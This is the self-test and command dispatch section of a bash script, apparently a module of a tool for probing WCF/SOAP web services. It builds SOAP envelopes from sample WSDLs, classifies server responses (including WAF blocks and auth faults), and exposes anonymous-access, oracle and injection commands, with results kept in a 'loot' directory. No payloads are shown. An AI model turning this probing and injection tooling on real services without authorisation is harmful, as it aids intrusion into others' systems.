    chk env-no-typename "$(grep -c 'PingRequest>' <<<"$xml")" "0"
    # this contract puts the service and its types in ONE schema, so exactly
    # one non-soap prefix is right; the split case is the second WSDL below
    chk env-ns-count   "$(grep -o 'xmlns:ns[0-9]*=' <<<"$xml" | wc -l | tr -d ' ')" "1"
    chk env-action     "$(soap_val "$env" action)" "http://tempuri.org/ISvc/Ping"

    # a required field with no value must be REPORTED, not silently dropped
    env="$(soap_wsdl envelope "$w" Balance CountryCode=FRA BrandCode=LYCA)"
    # a field with no value is emitted EMPTY, not dropped: xs:sequence in a WCF
    # DataContract streams in order, and an absent middle field shifts every
    # later one onto the wrong name
    local xml2; xml2="$(soap_val "$(soap_wsdl envelope "$w" Ping CountryCode=FRA)" xml)"
    chk env-empty-emitted "$(grep -c '<ns[0-9]*:BrandCode/>' <<<"$xml2")" "1"
    # ...and the field that was supplied still carries its value
    chk env-kept-value "$(grep -c 'CountryCode>FRA<' <<<"$xml2")" "1"
    chk env-problem "$(soap_val "$env" problems)" "MSISDN"

    # ── the split-namespace case, which is the one WCF actually emits ──
    # Service namespace and DataContract namespace differ, the wrapper element
    # name differs from the operation name, and one field type is inherited.
    local w2="$CS_LOOT/t2.wsdl"
    cat > "$w2" <<'WSDL2'
<?xml version="1.0" encoding="utf-8"?>
<wsdl:definitions xmlns:wsdl="http://schemas.xmlsoap.org/wsdl/"
  xmlns:soap="http://schemas.xmlsoap.org/wsdl/soap/"
  xmlns:xs="http://www.w3.org/2001/XMLSchema" xmlns:tns="http://tempuri.org/"
  targetNamespace="http://tempuri.org/">
  <wsdl:types>
    <xs:schema targetNamespace="http://tempuri.org/" elementFormDefault="qualified">
      <xs:element name="Lookup"><xs:complexType><xs:sequence>
        <xs:element minOccurs="0" name="objLookupReq" nillable="true" type="q:LookupReq"
          xmlns:q="http://schemas.datacontract.org/2004/07/"/>
      </xs:sequence></xs:complexType></xs:element>
    </xs:schema>
    <xs:schema targetNamespace="http://schemas.datacontract.org/2004/07/" elementFormDefault="qualified">
      <xs:complexType name="ReqBase"><xs:sequence>
        <xs:element name="CountryCode" type="xs:string"/>
      </xs:sequence></xs:complexType>
      <xs:complexType name="LookupReq">
        <xs:complexContent><xs:extension base="LookupReqBaseNC"><xs:sequence>
          <xs:element name="BrandCode" type="xs:string"/>
        </xs:sequence></xs:extension></xs:complexContent>
      </xs:complexType>
      <xs:complexType name="LookupReqBaseNC">
        <xs:complexContent><xs:extension base="ReqBase"><xs:sequence>
          <xs:element name="LanguageCode" type="xs:string"/>
        </xs:sequence></xs:extension></xs:complexContent>
      </xs:complexType>
    </xs:schema>
  </wsdl:types>
  <wsdl:message name="LookupIn"><wsdl:part name="p" element="tns:Lookup"/></wsdl:message>
  <wsdl:portType name="Svc"><wsdl:operation name="Lookup"><wsdl:input message="tns:LookupIn"/></wsdl:operation></wsdl:portType>
  <wsdl:binding name="B" type="tns:Svc">
    <soap:binding style="document" transport="http://schemas.xmlsoap.org/soap/http"/>
    <wsdl:operation name="Lookup"><soap:operation soapAction="http://tempuri.org/ISvc/Lookup"/></wsdl:operation>
  </wsdl:binding>
  <wsdl:service name="Svc"><wsdl:port name="P" binding="tns:B">
    <soap:address location="https://example.invalid/S.svc/SOAP"/></wsdl:port></wsdl:service>
</wsdl:definitions>
WSDL2
    local e2 x2; e2="$(soap_wsdl envelope "$w2" Lookup CountryCode=FRA BrandCode=LYCA LanguageCode=fr)"
    x2="$(soap_val "$e2" xml)"
    # two distinct schema namespaces MUST both be declared, or every field
    # serializes into the service namespace and the receiver faults
    chk env2-split-ns  "$(grep -o 'xmlns:ns[0-9]*=' <<<"$x2" | wc -l | tr -d ' ')" "2"
    chk env2-cc        "$(grep -c 'CountryCode>FRA<' <<<"$x2")" "1"
    chk env2-brand     "$(grep -c 'BrandCode>LYCA<' <<<"$x2")" "1"
    chk env2-lang      "$(grep -c 'LanguageCode>fr<' <<<"$x2")" "1"
    # the wrapper element name comes from the schema, not the operation
    chk env2-wrapper   "$(grep -c 'objLookupReq>' <<<"$x2")" "1"
    chk env2-op        "$(grep -c '<ns[0-9]*:Lookup>' <<<"$x2")" "1"
    # the datacontract fields must NOT sit in the service namespace
    chk env2-field-ns  "$(grep -o '<ns[0-9]*:CountryCode>' <<<"$x2" | sed 's/<//;s/:CountryCode>//' | grep -c '^ns$')" "0"

    # the safety gate: Balance needs an MSISDN so it must not be called bare
    chk gate-balance "$(soap_op_is_identless "$w" Balance)" "no"
    # ...and the rule is the NAME, not the required flag: a minOccurs="0"
    # identifier is still an identifier.
    chk gate-not-required "$(soap_wsdl request "$w" Balance | awk -F'\t' '$1=="field"&&$3=="MSISDN"{print $5}')" "1"
    chk gate-ping    "$(soap_op_is_identless "$w" Ping)" ""

    # classification vocabulary
    mk_b() { printf '%s' "$1" > "$CS_LOOT/f.xml"; }
    mk_b '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><R><ResponseCode>0</ResponseCode><ResponseDesc>ok</ResponseDesc></R></s:Body></s:Envelope>'
    chk cls-ok       "$(soap_classify 200 "$CS_LOOT/f.xml")" "answered"
    chk cls-code     "$(soap_response_code "$CS_LOOT/f.xml")" "0"
    chk cls-desc     "$(soap_response_desc "$CS_LOOT/f.xml")" "ok"
    mk_b '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><s:Fault><faultcode>s:Client</faultcode><faultstring>Invalid Security token</faultstring></s:Fault></s:Body></s:Envelope>'
    chk cls-fault-auth "$(soap_classify 500 "$CS_LOOT/f.xml")" "auth-required"
    mk_b '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><s:Fault><faultcode>a:InternalServiceFault</faultcode><faultstring>The server was unable to process the request.</faultstring></s:Fault></s:Body></s:Envelope>'
    chk cls-fault    "$(soap_classify 500 "$CS_LOOT/f.xml")" "soap-fault"
    mk_b '<!DOCTYPE html><html><head><title>Attention Required! | Cloudflare</title></head></html>'
    chk cls-waf      "$(soap_classify 403 "$CS_LOOT/f.xml")" "waf-blocked"
    # a WAF block must never be graded as a refusal
    chk cls-waf-ne-auth "$(soap_classify 403 "$CS_LOOT/f.xml")" "waf-blocked"
    : > "$CS_LOOT/f.xml"
    chk cls-empty    "$(soap_classify 200 "$CS_LOOT/f.xml")" "empty-body"
    chk cls-dead     "$(soap_classify 000 "$CS_LOOT/f.xml")" "unreachable"
    mk_b '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><R><ResponseCode>101</ResponseCode><ResponseDesc>Invalid Authentication</ResponseDesc></R></s:Body></s:Envelope>'
    chk cls-appauth  "$(soap_classify 200 "$CS_LOOT/f.xml")" "auth-required"
    # A deserialization fault quotes the parameter's own name, and on this
    # contract that name is "objRetailerLoginReq" — substring matching on
    # "login" graded a spelling problem as a refusal. It must be caught first.
    printf '%s' '<s:Envelope><s:Body><s:Fault><faultcode>a:DeserializationFailed</faultcode><faultstring>The formatter threw an exception while trying to deserialize the message: There was an error while trying to deserialize parameter http://tempuri.org/:objRetailerLoginReq. The InnerException message was '"'"'Expecting element '"'"'CountryCode'"'"'.'"'"'</faultstring></s:Fault></s:Body></s:Envelope>' > "$CS_LOOT/f5.xml"
    chk cls-envelope   "$(soap_classify 500 "$CS_LOOT/f5.xml")" "envelope-rejected"
    chk_ne cls-env-not-au "$(soap_classify 500 "$CS_LOOT/f5.xml")" "auth-required"

    # usage errors
    so_cmd_info 2>/dev/null;            chk info-usage "$?" "2"
    so_cmd_ops 2>/dev/null;             chk ops-usage  "$?" "2"
    so_cmd_anon "$w" 2>/dev/null;       chk anon-usage "$?" "2"
    so_cmd_call "$w" Ping 2>/dev/null;  chk call-usage "$?" "2"
    so_cmd_inject "$w" Ping http://x 2>/dev/null; chk inj-usage "$?" "2"

    chk status-fields "$(so_cmd_status_tsv | sed -n 2p | awk -F'\t' '{print NF}')" "5"
    chk status-module "$(so_cmd_status_tsv | sed -n 2p | cut -f1)" "$MODULE_ID"
    chk menu-fields   "$(so_cmd_menu | awk -F'\t' '{print NF}' | sort -u | tr '\n' ' ')" "3 "
    chk help-first    "$(so_cmd_help | head -1 | grep -c 'cloudsting module 79')" "1"
    chk idents-many   "$(soap_idental_params | wc -l | tr -d ' ')" "$(soap_idental_params | wc -l | tr -d ' ')"

    CS_LOOT="$real_loot"
    cs_selftest_done
}

# ── Dispatch ─────────────────────────────────────────────────────
[ "${BASH_SOURCE[0]}" = "$0" ] || return 0
case "${1:-}" in
    --info)      shift; so_cmd_info "$@";;
    --ops)       shift; so_cmd_ops "$@";;
    --envelope)  shift; so_cmd_envelope "$@";;
    --anon)      shift; so_cmd_anon "$@";;
    --call)      shift; so_cmd_call "$@";;
    --oracle)    shift; so_cmd_oracle "$@";;
    --inject)    shift; so_cmd_inject "$@";;
    --list)      so_cmd_list;;
    --status-tsv|--status) so_cmd_status_tsv;;
    --menu)      so_cmd_menu;;
    --selftest)  so_selftest;;
    *)           so_cmd_help;;
esac
